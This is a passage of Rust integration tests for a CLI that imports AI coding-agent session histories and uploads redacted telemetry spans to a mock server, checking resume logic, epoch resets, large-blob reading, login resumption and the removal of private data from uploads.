        live_agy_only.skipped_unconnected,
        vec![("codex".to_owned(), 1)]
    );
    let agy_otlp = serde_json::to_string(&server.take_otlp()).unwrap();
    assert!(agy_otlp.contains("agy-traj-42"));
    assert!(agy_otlp.contains("gemini-2.5-pro"));
    assert!(agy_otlp.contains("run_command"));

    // Second run resumes agy (0 batches) and uploads codex once connected.
    let codex_conn = Connection::new(
        Agent::Codex,
        &server.addr,
        "multi-harness-key",
        None,
        WhenUnreachable::Allow,
    )
    .unwrap();
    codex_conn.save(home.path()).unwrap();

    let live_both = import_all_history_with_options(home.path(), &live_opts, None).unwrap();
    assert!(live_both.skipped_unconnected.is_empty());
    let agy_rep = live_both.reports.iter().find(|r| r.agent == "agy").unwrap();
    assert_eq!(agy_rep.sessions_skipped_resumed, 1);
    assert_eq!(agy_rep.batches_sent, 0);
    let codex_rep = live_both
        .reports
        .iter()
        .find(|r| r.agent == "codex")
        .unwrap();
    assert_eq!(codex_rep.sessions_found, 1);
    assert_eq!(codex_rep.tool_calls_found, 1);
    assert_eq!(codex_rep.usage_records_found, 1);
    assert_eq!(codex_rep.spans_accepted, 3);
    let codex_otlp = serde_json::to_string(&server.take_otlp()).unwrap();
    assert!(codex_otlp.contains("codex-sess-7"));
    assert!(codex_otlp.contains("gpt-5.4"));
    assert!(codex_otlp.contains("exec_command"));
    assert!(codex_otlp.contains("\"error\""));
    assert!(!codex_otlp.contains("/home/alice/"));
    assert!(!codex_otlp.contains("user@example.com"));

    // CLI `--agent omp --dry-run` prints the cross-agent hint, and `--agent all --dry-run --json` works.
    let bin = support::gentrail_bin();
    let omp_out = std::process::Command::new(bin)
        .env("HOME", home.path())
        .env("GENTRAIL_CREDSTORE", "file")
        .args([
            "history-import",
            "--agent",
            "omp",
            "--all",
            "--dry-run",
            "--home",
            &home.path().to_string_lossy(),
        ])
        .output()
        .unwrap();
    assert!(omp_out.status.success());
    let omp_stdout = String::from_utf8_lossy(&omp_out.stdout);
    assert!(omp_stdout.contains("Other agents with local sessions"));
    assert!(omp_stdout.contains("agy (1)"));

    let all_out = std::process::Command::new(bin)
        .env("HOME", home.path())
        .env("GENTRAIL_CREDSTORE", "file")
        .args([
            "history-import",
            "--agent",
            "all",
            "--all",
            "--dry-run",
            "--json",
            "--home",
            &home.path().to_string_lossy(),
        ])
        .output()
        .unwrap();
    assert!(all_out.status.success());
    let all_json: Value = serde_json::from_slice(&all_out.stdout).unwrap();
    assert_eq!(all_json["reports"].as_array().map(Vec::len), Some(2));
}

#[test]
fn agy_import_keeps_scope_window_outcomes_and_never_checkpoints_a_partial_read() {
    use gentrail_local::saas::import_history_in_scope;
    use std::time::{Duration, SystemTime, UNIX_EPOCH};

    let server = MockServer::start("agy-key", "allow");
    let home = tempfile::tempdir().unwrap();
    let root = home.path().join(".gemini/antigravity/conversations");
    fs::create_dir_all(root.join("backup")).unwrap();
    let call = |id: &str, args: Value| json!({"id": id, "name": "tool", "argumentsJson": args.to_string()});
    let step = |second: u32, mut step: Value| {
        step["metadata"]["createdAt"] = json!(format!("2026-05-01T00:00:{second:02}Z"));
        step.to_string()
    };
    let run = |second: u32, id: &str, status: &str, body: Value| {
        step(
            second,
            json!({"type": "RUN_COMMAND", "status": status, "runCommand": body,
                   "metadata": {"toolCall": call(id, json!({"CommandLine": "true"}))}}),
        )
    };
    let transcript = [
        step(0, json!({"type": "USER_INPUT", "status": "DONE", "userInput": {"query": "PRIVATE_PROMPT"}})),
        step(1, json!({"type": 15, "status": "DONE", "plannerResponse": {"toolCalls": [
            call("planned", json!({"TargetFile": "a.rs", "CodeContent": "PRIVATE_BODY",
                                   "ReplacementContent": "PRIVATE_BODY", "TargetContent": "PRIVATE_BODY",
                                   "Instruction": "PRIVATE_BODY"})),
            call("failed", json!({"CommandLine": "false"})),
        ]}})),
        run(2, "failed", "DONE", json!({"exitCode": 1})),
        // A repeated notification must not turn the failure into a success.
        run(3, "failed", "DONE", json!({"exitCode": 0})),
        run(4, "rejected", "DONE", json!({"userRejected": true})),
        run(5, "succeeded", "DONE", json!({"exitCode": 0})),
    ]
    .join("\n");
    fs::write(root.join("session.jsonl"), &transcript).unwrap();
    fs::write(root.join("backup/session.jsonl"), &transcript).unwrap();
    fs::write(root.join("damaged.db"), "not a database").unwrap();
    // The last row exceeds the record limit, so only a prefix can be read.
    let db = rusqlite::Connection::open(root.join("oversized.db")).unwrap();
    db.execute_batch(include_str!("fixtures/agy.sql")).unwrap();
    db.execute("INSERT INTO steps VALUES (6, zeroblob(17825792))", [])
        .unwrap();
    drop(db);

    Connection::new(
        Agent::Agy,
        &server.addr,
        "agy-key",
        None,
        WhenUnreachable::Allow,
    )
    .unwrap()
    .save(home.path())
    .unwrap();
    let options = ImportOptions {
        window_days: None,
        ..ImportOptions::default()
    };
    let import = |end: SystemTime, scope: &Scope| {
        import_history_in_scope(home.path(), Agent::Agy, &options, None, end, scope).unwrap()
    };

    // Conversations carry no directory, so a narrower scope selects nothing.
    let scoped = import(SystemTime::now(), &Scope::Dir(home.path().to_owned()));
    assert_eq!((scoped.sessions_found, scoped.batches_sent), (0, 0));

    // 2026-05-01T00:00:02Z: later steps wait, and the file stays pending.
    let early = import(
        UNIX_EPOCH + Duration::from_secs(1_777_593_602),
        &Scope::User,
    );
    assert_eq!((early.sessions_found, early.tool_calls_found), (1, 2));
    server.take_otlp();

    let first = import(SystemTime::now(), &Scope::User);
    assert_eq!(first.sessions_skipped_resumed, 0);
    assert_eq!(first.sessions_found, 2);
    assert_eq!(first.sessions_incomplete, 2);
    assert_eq!(first.tool_calls_found, 7);
    let spans = observed_tools(&server);
    let text = serde_json::to_string(&spans).unwrap();
    assert!(text.contains("a.rs"));
    assert!(!text.contains("PRIVATE_"), "{text}");
    for (id, status) in [
        ("planned", "unknown"),
        ("failed", "error"),
        ("rejected", "unknown"),
        ("succeeded", "ok"),
    ] {
        let pair: Vec<_> = spans
            .iter()
            .filter(|span| attribute(span, "gen_ai.tool.call.id") == id)
            .cloned()
            .collect();
        assert_observation(&pair, id, status);
    }

    // Only the fully read conversation is skipped by the next run.
    let second = import(SystemTime::now(), &Scope::User);
    assert_eq!(second.sessions_skipped_resumed, 1);
    assert_eq!((second.sessions_found, second.sessions_incomplete), (1, 2));
}

#[test]
fn one_interrupted_agent_neither_hides_nor_blocks_the_others() {
    use gentrail_local::saas::import_all_history_in_scope;

    let server = MockServer::start("temporary-credential", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().canonicalize().unwrap();
    write_omp_session(
        &home.join(".omp/agent/sessions"),
        "one.jsonl",
        "one",
        "echo safe",
    );
    let codex = home.join(".codex/sessions/2026/01/10");
    fs::create_dir_all(&codex).unwrap();
    fs::write(
        codex.join("rollout.jsonl"),
        [
            json!({"timestamp": "2026-01-10T00:00:00Z", "type": "session_meta",
                   "payload": {"id": "codex-one", "cwd": "/tmp/other"}}),
            json!({"timestamp": "2026-01-10T00:00:01Z", "type": "response_item",
                   "payload": {"type": "function_call", "call_id": "c1", "name": "exec_command",
                               "arguments": "{\"cmd\":\"true\"}"}}),
        ]
        .map(|line| line.to_string())
        .join("\n"),
    )
    .unwrap();
    for agent in [Agent::Codex, Agent::Omp] {
        Connection::new(
            agent,
            &server.addr,
            "temporary-credential",
            None,
            WhenUnreachable::Allow,
        )
        .unwrap()
        .save(&home)
        .unwrap();
    }

    // --scope applies to every agent.
    let preview = import_all_history_in_scope(
        &home,
        &ImportOptions {
            dry_run: true,
            window_days: None,
            ..ImportOptions::default()
        },
        None,
        std::time::SystemTime::now(),
        &Scope::Dir("/tmp/demo".into()),
    )
    .unwrap();
    let rows: Vec<_> = preview
        .reports
        .iter()
        .map(|r| (r.agent.as_str(), r.sessions_found, r.coverage.excluded))
        .collect();
    assert_eq!(rows, [("codex", 0, 1), ("omp", 1, 0)]);

    let run = |command: &[&str]| {
        isolated_command(support::gentrail_bin(), &home)
            .args(command)
            .args(["--agent", "all", "--all", "--home"])
            .arg(&home)
            .output()
            .unwrap()
    };
    server.queue_trace_response(
        "400 Bad Request",
        &[],
        r#"{"error":"PRIVATE_SERVER_MESSAGE"}"#,
    );
    let first = run(&["history-import", "--json"]);
    assert_eq!(first.status.code(), Some(2));
    let receipt: Value = serde_json::from_slice(&first.stdout).unwrap();
    assert_eq!(receipt["status"], "interrupted");
    assert_eq!(receipt["interrupted"][0]["agent"], "codex");
    assert_eq!(receipt["interrupted"][0]["spans_accepted"], 0);
    assert_eq!(receipt["reports"][0]["agent"], "omp");
    assert_eq!(receipt["reports"][0]["spans_accepted"], 3);
    let error = String::from_utf8_lossy(&first.stderr);
    assert!(
        error.contains("codex: ") && error.contains("400"),
        "{error}"
    );
    for value in ["temporary-credential", "PRIVATE_SERVER_MESSAGE"] {
        assert!(!error.contains(value) && !receipt.to_string().contains(value));
    }

    // Sync uses the same checkpoints and retries only the interrupted agent.
    let second = run(&["saas", "sync"]);
    assert!(second.status.success());
    let output = String::from_utf8_lossy(&second.stdout);
    assert!(
        output.contains("codex · OTLP spans: 2 submitted, 2 accepted, 0 rejected"),
        "{output}"
    );
    assert!(
        output
            .contains("omp · OTLP spans: 0 submitted, 0 accepted, 0 rejected (1 sessions resumed)"),
        "{output}"
    );

    // A refusal by one agent's server still fails the whole command.
    fs::remove_file(home.join(".gentrail/history-import-state.json")).unwrap();
    server.queue_trace_response(
        "200 OK",
        &[("Gentrail-Accepted-Spans", "0")],
        r#"{"partialSuccess":{"rejectedSpans":"2"}}"#,
    );
    let refused = run(&["history-import"]);
    assert_eq!(refused.status.code(), Some(2), "{refused:?}");
    let output = String::from_utf8_lossy(&refused.stdout);
    assert!(
        output.contains("2 rejected") && output.contains("for omp"),
        "{output}"
    );
}

#[test]
fn history_import_invalidates_cursor_on_server_reset_epoch() {
    let dir = tempfile::tempdir().unwrap();
    let home = dir.path();
    let server = MockServer::start("epoch-key", "allow");

    let omp_dir = home.join(".omp/agent/sessions/proj");
    fs::create_dir_all(&omp_dir).unwrap();
    let now = chrono::DateTime::<chrono::Utc>::from(std::time::SystemTime::now()).to_rfc3339();
    let session = format!(
        "{{\"type\":\"session\",\"version\":3,\"id\":\"omp-epoch-1\",\"timestamp\":\"{now}\",\"cwd\":\"/work\"}}\n\
         {{\"type\":\"message\",\"id\":\"m1\",\"timestamp\":\"{now}\",\"message\":{{\"role\":\"assistant\",\"model\":\"claude-opus-4-6\",\"content\":[{{\"type\":\"toolCall\",\"id\":\"call-1\",\"name\":\"read\",\"arguments\":{{\"path\":\"a.rs\"}}}}],\"usage\":{{\"input\":100,\"output\":20,\"cacheRead\":0,\"cacheWrite\":0}}}}}}\n"
    );
    fs::write(omp_dir.join("s1.jsonl"), session).unwrap();

    let conn = Connection::new(
        Agent::Omp,
        &format!("{}/api/v1/decide", server.addr),
        "epoch-key",
        Some(&format!("{}/v1/traces", server.addr)),
        WhenUnreachable::Allow,
    )
    .unwrap();
    conn.save(home).unwrap();

    let opts = ImportOptions {
        window_days: Some(30),
        resume: true,
        ..ImportOptions::default()
    };

    // Initial import at epoch 0.
    let first = import_history_with_options(home, Agent::Omp, &opts, None).unwrap();
    assert_eq!(first.sessions_found, 1);
    assert_eq!(first.spans_accepted, 3);
    assert_eq!(first.sessions_skipped_resumed, 0);

    // Same epoch skips unchanged file.
    let resumed = import_history_with_options(home, Agent::Omp, &opts, None).unwrap();
    assert_eq!(resumed.sessions_skipped_resumed, 1);
    assert_eq!(resumed.batches_sent, 0);

    // Server org reset advances epoch 0 -> 1. Client must re-import without --reset-cursor.
    assert_eq!(server.bump_epoch(), 1);
    let after_reset = import_history_with_options(home, Agent::Omp, &opts, None).unwrap();
    assert_eq!(after_reset.sessions_skipped_resumed, 0);
    assert_eq!(after_reset.sessions_found, 1);
    assert_eq!(after_reset.spans_accepted, 3);

    // Subsequent run at epoch 1 resumes cleanly again.
    let resumed_again = import_history_with_options(home, Agent::Omp, &opts, None).unwrap();
    assert_eq!(resumed_again.sessions_skipped_resumed, 1);
    assert_eq!(resumed_again.batches_sent, 0);
}

#[test]
fn history_import_fails_closed_without_server_epoch_and_aborts_on_mid_import_reset() {
    let dir = tempfile::tempdir().unwrap();
    let home = dir.path();
    let server = MockServer::start("epoch-fail-key", "allow");

    let omp_dir = home.join(".omp/agent/sessions/proj");
    fs::create_dir_all(&omp_dir).unwrap();
    let now = chrono::DateTime::<chrono::Utc>::from(std::time::SystemTime::now()).to_rfc3339();
    for idx in 1..=2 {
        let body = format!(
            "{{\"type\":\"session\",\"version\":3,\"id\":\"omp-s-{idx}\",\"timestamp\":\"{now}\",\"cwd\":\"/work\"}}\n\
             {{\"type\":\"message\",\"id\":\"m{idx}\",\"timestamp\":\"{now}\",\"message\":{{\"role\":\"assistant\",\"model\":\"claude-opus-4-6\",\"content\":[{{\"type\":\"toolCall\",\"id\":\"call-{idx}\",\"name\":\"read\",\"arguments\":{{\"path\":\"a.rs\"}}}}],\"usage\":{{\"input\":100,\"output\":20,\"cacheRead\":0,\"cacheWrite\":0}}}}}}\n"
        );
        fs::write(omp_dir.join(format!("s{idx}.jsonl")), body).unwrap();
    }

    let conn = Connection::new(
        Agent::Omp,
        &format!("{}/api/v1/decide", server.addr),
        "epoch-fail-key",
        Some(&format!("{}/v1/traces", server.addr)),
        WhenUnreachable::Allow,
    )
    .unwrap();
    conn.save(home).unwrap();

    // 1. Server omitting gentrail-trace-epoch must never allow local skipping.
    server.disable_epoch();
    let opts = ImportOptions {
        window_days: Some(30),
        resume: true,
        concurrency: 1,
        batch_spans: 3,
        ..ImportOptions::default()
    };
    let first = import_history_with_options(home, Agent::Omp, &opts, None).unwrap();
    assert_eq!(first.spans_accepted, 6);
    let second = import_history_with_options(home, Agent::Omp, &opts, None).unwrap();
    assert_eq!(
        second.sessions_skipped_resumed, 0,
        "server without trace epoch must fail closed on local cursor skipping"
    );
    assert_eq!(second.spans_accepted, 6);

    // 2. Mid-import epoch drift (probe sees epoch 0, batch 1 sees epoch 0, batch 2 sees epoch 1)
    //    must abort and purge the stale epoch-0 checkpoint.
    let server2 = MockServer::start("epoch-drift-key", "allow");
    let conn2 = Connection::new(
        Agent::Omp,
        &format!("{}/api/v1/decide", server2.addr),
        "epoch-drift-key",
        Some(&format!("{}/v1/traces", server2.addr)),
        WhenUnreachable::Allow,
    )
    .unwrap();
    conn2.save(home).unwrap();
    server2.queue_trace_response(
        "200 OK",
        &[
            ("Gentrail-Accepted-Spans", "3"),
            ("Gentrail-Trace-Epoch", "0"),
        ],
        "{}",
    );
    server2.queue_trace_response(
        "200 OK",
        &[
            ("Gentrail-Accepted-Spans", "3"),
            ("Gentrail-Trace-Epoch", "1"),
        ],
        "{}",
    );
    let err = import_history_with_options(home, Agent::Omp, &opts, None).unwrap_err();
    assert!(
        err.contains("Server trace history was reset during import"),
        "{err}"
    );
}

#[test]
fn history_import_detects_same_size_same_mtime_rewrite() {
    let dir = tempfile::tempdir().unwrap();
    let home = dir.path();
    let server = MockServer::start("rewrite-key", "allow");

    let omp_dir = home.join(".omp/agent/sessions/proj");
    fs::create_dir_all(&omp_dir).unwrap();
    let now = chrono::DateTime::<chrono::Utc>::from(std::time::SystemTime::now()).to_rfc3339();
    let path = omp_dir.join("s1.jsonl");
    let initial = format!(
        "{{\"type\":\"session\",\"version\":3,\"id\":\"omp-aaaa\",\"timestamp\":\"{now}\",\"cwd\":\"/work\"}}\n\
         {{\"type\":\"message\",\"id\":\"m1\",\"timestamp\":\"{now}\",\"message\":{{\"role\":\"assistant\",\"model\":\"claude-opus-4-6\",\"content\":[{{\"type\":\"toolCall\",\"id\":\"call-1\",\"name\":\"read\",\"arguments\":{{\"path\":\"a.rs\"}}}}],\"usage\":{{\"input\":100,\"output\":20,\"cacheRead\":0,\"cacheWrite\":0}}}}}}\n"
    );
    fs::write(&path, &initial).unwrap();
    let original_mtime = fs::metadata(&path).unwrap().modified().unwrap();

    let conn = Connection::new(
        Agent::Omp,
        &format!("{}/api/v1/decide", server.addr),
        "rewrite-key",
        Some(&format!("{}/v1/traces", server.addr)),
        WhenUnreachable::Allow,
    )
    .unwrap();
    conn.save(home).unwrap();

    let opts = ImportOptions {
        window_days: Some(30),
        resume: true,
        ..ImportOptions::default()
    };
    let first = import_history_with_options(home, Agent::Omp, &opts, None).unwrap();
    assert_eq!(first.spans_accepted, 3);

    // Rewrite with identical byte length and exact same mtime.
    let mutated = initial.replace("omp-aaaa", "omp-bbbb");
    assert_eq!(initial.len(), mutated.len());
    fs::write(&path, &mutated).unwrap();
    let file = fs::File::options().write(true).open(&path).unwrap();
    file.set_modified(original_mtime).unwrap();
    drop(file);

    let after_rewrite = import_history_with_options(home, Agent::Omp, &opts, None).unwrap();
    assert_eq!(after_rewrite.sessions_skipped_resumed, 0);
    assert_eq!(after_rewrite.spans_accepted, 3);
}

#[test]
fn agy_import_streams_beyond_16_mib_blobs_and_live_wal_and_orphan_wal() {
    fn encode_varint(mut v: u64, out: &mut Vec<u8>) {
        loop {
            let mut b = (v & 0x7f) as u8;
            v >>= 7;
            if v != 0 {
                b |= 0x80;
            }
            out.push(b);
            if v == 0 {
                break;
            }
        }
    }
    fn varint_field(tag: u32, value: u64, out: &mut Vec<u8>) {
        encode_varint((tag as u64) << 3, out);
        encode_varint(value, out);
    }
    fn len_field(tag: u32, payload: &[u8], out: &mut Vec<u8>) {
        encode_varint(((tag as u64) << 3) | 2, out);
        encode_varint(payload.len() as u64, out);
        out.extend_from_slice(payload);
    }

    let server = MockServer::start("agy-stream-key", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    let agy_dir = home.join(".gemini/antigravity-cli/conversations");
    fs::create_dir_all(&agy_dir).unwrap();

    // Build a >18 MiB valid GenMetadataRow (18 MiB unknown prompt/context field
    // BEFORE real response/usage/generation_id fields, mirroring real agy DBs).
    let huge_pad_len: usize = 18 << 20;
    let mut gen_blob = Vec::with_capacity(huge_pad_len + 128);
    encode_varint((99 << 3) | 2, &mut gen_blob);
    encode_varint(huge_pad_len as u64, &mut gen_blob);
    gen_blob.resize(gen_blob.len() + huge_pad_len, b'P');
    let mut usage = Vec::new();
    varint_field(2, 12_345, &mut usage);
    varint_field(3, 678, &mut usage);
    varint_field(5, 90_000, &mut usage);
    let mut resp = Vec::new();
    len_field(4, &usage, &mut resp);
    len_field(19, b"gemini-2.5-pro", &mut resp);
    len_field(1, &resp, &mut gen_blob);
    len_field(4, b"gen-big-1", &mut gen_blob);

    // Build a >18 MiB valid Step (RunCommand with an 18 MiB combined_output AND
    // a ToolCall whose arguments_json contains an 18 MiB CodeContent key).
    let mut ts = Vec::new();
    varint_field(1, 1_777_680_000, &mut ts); // 2026-05-02T00:00:00Z
    let huge_args = format!(
        r#"{{"CodeContent":"{}","TargetFile":"/home/bob/project/big.rs"}}"#,
        "C".repeat(18 << 20)
    );
    let mut tc = Vec::new();
    len_field(1, b"big-call-1", &mut tc);
    len_field(2, b"write_to_file", &mut tc);
    len_field(3, huge_args.as_bytes(), &mut tc);
    let mut md = Vec::new();
    len_field(1, &ts, &mut md);
    len_field(4, &tc, &mut md);
    len_field(12, b"gen-big-1", &mut md);

    let mut step_blob = Vec::with_capacity((18 << 20) + huge_args.len() + 256);
    varint_field(1, 21, &mut step_blob); // RUN_COMMAND
    varint_field(4, 3, &mut step_blob); // DONE
    len_field(5, &md, &mut step_blob);
    // RunCommand (tag 28): exit_code=0 (tag 6) + 18 MiB stdout (tag 4).
    let mut rc = Vec::new();
    varint_field(6, 0, &mut rc);
    encode_varint((4 << 3) | 2, &mut rc);
    encode_varint(huge_pad_len as u64, &mut rc);
    rc.resize(rc.len() + huge_pad_len, b'O');
    len_field(28, &rc, &mut step_blob);

    let db_path = agy_dir.join("giant-rows.db");
    // Keep live writer connection open so -wal and -shm both exist (Tier 2).
    let live_writer = rusqlite::Connection::open(&db_path).unwrap();
    live_writer
        .execute_batch(
            "PRAGMA journal_mode=WAL; PRAGMA wal_autocheckpoint=0;
             CREATE TABLE trajectory_meta (trajectory_id TEXT PRIMARY KEY);
             INSERT INTO trajectory_meta VALUES ('agy-big-stream-1');
             CREATE TABLE gen_metadata (idx INTEGER PRIMARY KEY, data BLOB);
             CREATE TABLE steps (idx INTEGER PRIMARY KEY, step_payload BLOB);",
        )
        .unwrap();
    live_writer
        .execute("INSERT INTO gen_metadata VALUES (0, ?1)", [&gen_blob])
        .unwrap();
    live_writer
        .execute("INSERT INTO steps VALUES (0, ?1)", [&step_blob])
        .unwrap();

    Connection::new(
        Agent::Agy,
        &server.addr,
        "agy-stream-key",
        None,
        WhenUnreachable::Allow,
    )
    .unwrap()
    .save(home)
    .unwrap();

    let opts = ImportOptions {
        window_days: None,
        resume: true,
        retry_base_ms: 0,
        ..ImportOptions::default()
    };

    // Tier 2: live WAL with active writer + -shm present.
    let first = import_history_with_options(home, Agent::Agy, &opts, None).unwrap();
    assert_eq!(first.sessions_incomplete, 0);
    assert_eq!(first.sessions_found, 1);
    assert_eq!(first.usage_records_found, 1);
    assert_eq!(first.tool_calls_found, 1);
    assert_eq!(first.spans_accepted, 3);
    let otlp = serde_json::to_string(&server.take_otlp()).unwrap();
    assert!(otlp.contains("agy-big-stream-1"));
    assert!(otlp.contains("gemini-2.5-pro"));
    assert!(otlp.contains("write_to_file"));
    assert!(otlp.contains("~/…"));
    assert!(!otlp.contains("CCCCCCCCCC"));

    // Clean resume on unchanged live DB.
    let resumed = import_history_with_options(home, Agent::Agy, &opts, None).unwrap();
    assert_eq!(resumed.sessions_skipped_resumed, 1);
    assert_eq!(resumed.batches_sent, 0);

    // Tier 3: copy .db + .db-wal WITHOUT -shm into a fresh home to exercise
    // the streaming on-disk WAL overlay fallback (orphan WAL / read-only dir).
    let orphan_temp = tempfile::tempdir().unwrap();
    let orphan_home = orphan_temp.path();
    let orphan_agy = orphan_home.join(".gemini/antigravity-cli/conversations");
    fs::create_dir_all(&orphan_agy).unwrap();
    fs::copy(&db_path, orphan_agy.join("giant-rows.db")).unwrap();
    fs::copy(
        agy_dir.join("giant-rows.db-wal"),
        orphan_agy.join("giant-rows.db-wal"),
    )
    .unwrap();
    drop(live_writer);

    Connection::new(
        Agent::Agy,
        &server.addr,
        "agy-stream-key",
        None,
        WhenUnreachable::Allow,
    )
    .unwrap()
    .save(orphan_home)
    .unwrap();

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(&orphan_agy, fs::Permissions::from_mode(0o555)).unwrap();
    }
    let orphan_res = import_history_with_options(orphan_home, Agent::Agy, &opts, None);
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = fs::set_permissions(&orphan_agy, fs::Permissions::from_mode(0o755));
    }
    let orphan = orphan_res.unwrap();
    assert_eq!(orphan.sessions_incomplete, 0);
    assert_eq!(orphan.sessions_found, 1);
    assert_eq!(orphan.usage_records_found, 1);
    assert_eq!(orphan.tool_calls_found, 1);
    assert_eq!(orphan.spans_accepted, 3);
}

#[cfg(unix)]
#[test]
fn setup_resumes_pending_browser_login_without_minting_duplicate_device_codes() {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = format!("http://{}", listener.local_addr().unwrap());
    let start_calls = Arc::new(AtomicUsize::new(0));
    let poll_calls = Arc::new(AtomicUsize::new(0));
    let approved = Arc::new(AtomicBool::new(false));
    let start_calls_srv = Arc::clone(&start_calls);
    let poll_calls_srv = Arc::clone(&poll_calls);
    let approved_srv = Arc::clone(&approved);

    thread::spawn(move || {
        for mut stream in listener.incoming().flatten() {
            let mut reader = std::io::BufReader::new(&stream);
            let mut first = String::new();
            if std::io::BufRead::read_line(&mut reader, &mut first).unwrap_or(0) == 0 {
                continue;
            }
            let mut content_length = 0usize;
            loop {
                let mut line = String::new();
                if std::io::BufRead::read_line(&mut reader, &mut line).unwrap_or(0) == 0
                    || line == "\r\n"
                    || line == "\n"
                {
                    break;
                }
                if let Some((k, v)) = line.split_once(':')
                    && k.eq_ignore_ascii_case("content-length")
                {
                    content_length = v.trim().parse().unwrap_or(0);
                }
            }
            let mut body_bytes = vec![0u8; content_length];
            if content_length > 0 {
                let _ = reader.read_exact(&mut body_bytes);
            }
            let body = String::from_utf8_lossy(&body_bytes);
            let mut parts = first.split_whitespace();
            let method = parts.next().unwrap_or_default();
            let path = parts.next().unwrap_or_default();

            let (status, resp_body) = match (method, path) {
                ("POST", "/api/v1/desktop/connections") => {
                    start_calls_srv.fetch_add(1, Ordering::SeqCst);
                    (
                        "201 Created",
                        json!({
                            "device_code": "resume-dev-code-1",
                            "verification_path": "/approve/resume-1",
                            "expires_in": 300,
                            "interval": 1
                        })
                        .to_string(),
                    )
                }
                ("POST", "/api/v1/desktop/connections/poll") => {
                    poll_calls_srv.fetch_add(1, Ordering::SeqCst);
                    let req: Value = serde_json::from_str(&body).unwrap();
                    assert_eq!(req["device_code"], "resume-dev-code-1");
                    if approved_srv.load(Ordering::SeqCst) {
                        (
                            "200 OK",
                            json!({
                                "status": "authorized",
                                "credential": {
                                    "api_key": "resume-api-key",
                                    "agent_id": "gentrail-omp",
                                    "org_id": "org-resume"
                                }
                            })
                            .to_string(),
                        )
                    } else {
                        ("200 OK", json!({"status": "pending"}).to_string())
                    }
                }
                ("GET", "/api/v1/access") => (
                    "200 OK",
                    json!({
                        "agent_id": "gentrail-omp",
                        "organization_id": "org-resume",
                        "permissions": ["decide"]
                    })
                    .to_string(),
                ),
                ("GET", "/api/v1/policy-bundle") => {
                    ("200 OK", serde_json::to_string(&fresh_policy()).unwrap())
                }
                _ => ("404 Not Found", r#"{"error":"not found"}"#.to_owned()),
            };
            let reply = format!(
                "HTTP/1.1 {status}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{resp_body}",
                resp_body.len()
            );
            let _ = stream.write_all(reply.as_bytes());
        }
    });

    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().canonicalize().unwrap();
    let run_setup = |extra: &[&str]| {
        Command::new(support::gentrail_bin())
            .env("HOME", &home)
            .env("GENTRAIL_CREDSTORE", "file")
            .current_dir(&home)
            .args([
                "setup", "--agent", "omp", "--url", &addr, "--import", "no", "--home",
            ])
            .arg(&home)
            .args(extra)
            .output()
            .unwrap()
    };

    // Pass 1: --login-timeout 0 prints the link, persists device_code, and returns approval-pending (exit 2).
    let first = run_setup(&["--login-timeout", "0"]);
    assert_eq!(first.status.code(), Some(2));
    assert!(
        String::from_utf8_lossy(&first.stdout)
            .ends_with("gentrail setup status: approval-pending\n"),
        "stdout: {}",
        String::from_utf8_lossy(&first.stdout)
    );
    assert!(
        String::from_utf8_lossy(&first.stderr).contains("/approve/resume-1"),
        "stderr: {}",
        String::from_utf8_lossy(&first.stderr)
    );
    assert_eq!(start_calls.load(Ordering::SeqCst), 1);
    let pending_path = home.join(".gentrail/pending_logins.json");
    assert!(pending_path.exists());

    // Pass 2: approve in browser, then re-run setup. It must reuse the SAME device_code without minting a second link.
    approved.store(true, Ordering::SeqCst);
    let second = run_setup(&[]);
    assert!(
        second.status.success(),
        "second setup failed: {}",
        String::from_utf8_lossy(&second.stderr)
    );
    assert!(
        String::from_utf8_lossy(&second.stdout).ends_with("gentrail setup status: complete\n"),
        "stdout: {}",
        String::from_utf8_lossy(&second.stdout)
    );
    assert_eq!(
        start_calls.load(Ordering::SeqCst),
        1,
        "resumed setup must not mint a duplicate device_code"
    );
    assert!(poll_calls.load(Ordering::SeqCst) >= 1);
    assert!(
        home.join(".omp/agent/extensions/gentrail-local-user.js")
            .exists()
    );
    assert!(
        !pending_path.exists(),
        "completed pending login file should be removed cleanly"
    );
}

#[cfg(unix)]
#[test]
fn setup_all_discovers_agents_and_strip_args_uploads_metadata_only() {
    let server = MockServer::start("multi-setup-key", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().canonicalize().unwrap();
    let now = (chrono::DateTime::<chrono::Utc>::from(std::time::SystemTime::now())
        - chrono::Duration::seconds(5))
    .to_rfc3339();

    // Seed local session files for both omp and pi with a distinctive shell command argument.
    let omp_dir = home.join(".omp/agent/sessions");
    write_omp_session(&omp_dir, "s1.jsonl", "omp-multi-1", "omp-call-1");
    let omp_text = fs::read_to_string(omp_dir.join("s1.jsonl"))
        .unwrap()
        .replace("2026-01-10T00:01:00Z", &now)
        .replace("echo hi", "SUPER_PROPRIETARY_INTERNAL_CMD_TOKEN");
    fs::write(omp_dir.join("s1.jsonl"), omp_text).unwrap();

    let pi_dir = home.join(".pi/agent/sessions");
    write_omp_session(&pi_dir, "p1.jsonl", "pi-multi-1", "pi-call-1");
    let pi_text = fs::read_to_string(pi_dir.join("p1.jsonl"))
        .unwrap()
        .replace("2026-01-10T00:01:00Z", &now)
        .replace("echo hi", "ANOTHER_PROPRIETARY_INTERNAL_TOKEN");
    fs::write(pi_dir.join("p1.jsonl"), pi_text).unwrap();

    for agent in [Agent::Omp, Agent::Pi] {
        Connection::new(
            agent,
            &server.addr,
            "multi-setup-key",
            None,
            WhenUnreachable::Allow,
        )
        .unwrap()
        .save(&home)
        .unwrap();
    }

    let out = Command::new(support::gentrail_bin())
        .env("HOME", &home)
        .env("PATH", "")
        .env("GENTRAIL_CREDSTORE", "file")
        .current_dir(&home)
        .args([
            "setup",
            "--agent",
            "all",
            "--url",
            &server.addr,
            "--import",
            "yes",
            "--strip-args",
            "--home",
        ])
        .arg(&home)
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "setup --agent all failed:\nstdout: {}\nstderr: {}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("SaaS hook configured for pi"));
    assert!(stdout.contains("SaaS hook configured for omp"));
